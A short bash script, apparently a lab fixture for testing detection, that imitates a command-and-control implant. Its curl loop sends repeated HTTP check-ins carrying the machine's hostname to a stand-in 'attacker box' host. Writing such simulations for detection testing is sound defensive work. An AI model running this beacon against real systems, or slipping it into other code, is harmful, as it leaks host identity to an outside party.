#!/usr/bin/env bash
# Post-exploitation: C2 beaconing. Sends regular small HTTP check-ins to the
# attacker box, imitating an implant polling for commands. Benign, lab-only:
# each beat is a plain curl. The agent should log repeated outbound connections.
set -u

host="${1:-attaquant}"
count="${2:-8}"
port="${3:-8080}"
interval="${INTERVAL_S:-1}"

echo "[c2_beacon] ${count} beats to ${host}:${port}"
for i in $(seq 1 "$count"); do
  curl -s -m 3 "http://${host}:${port}/beacon?id=$(hostname)&n=${i}" >/dev/null || true
  sleep "$interval"
done
echo "[c2_beacon] done"
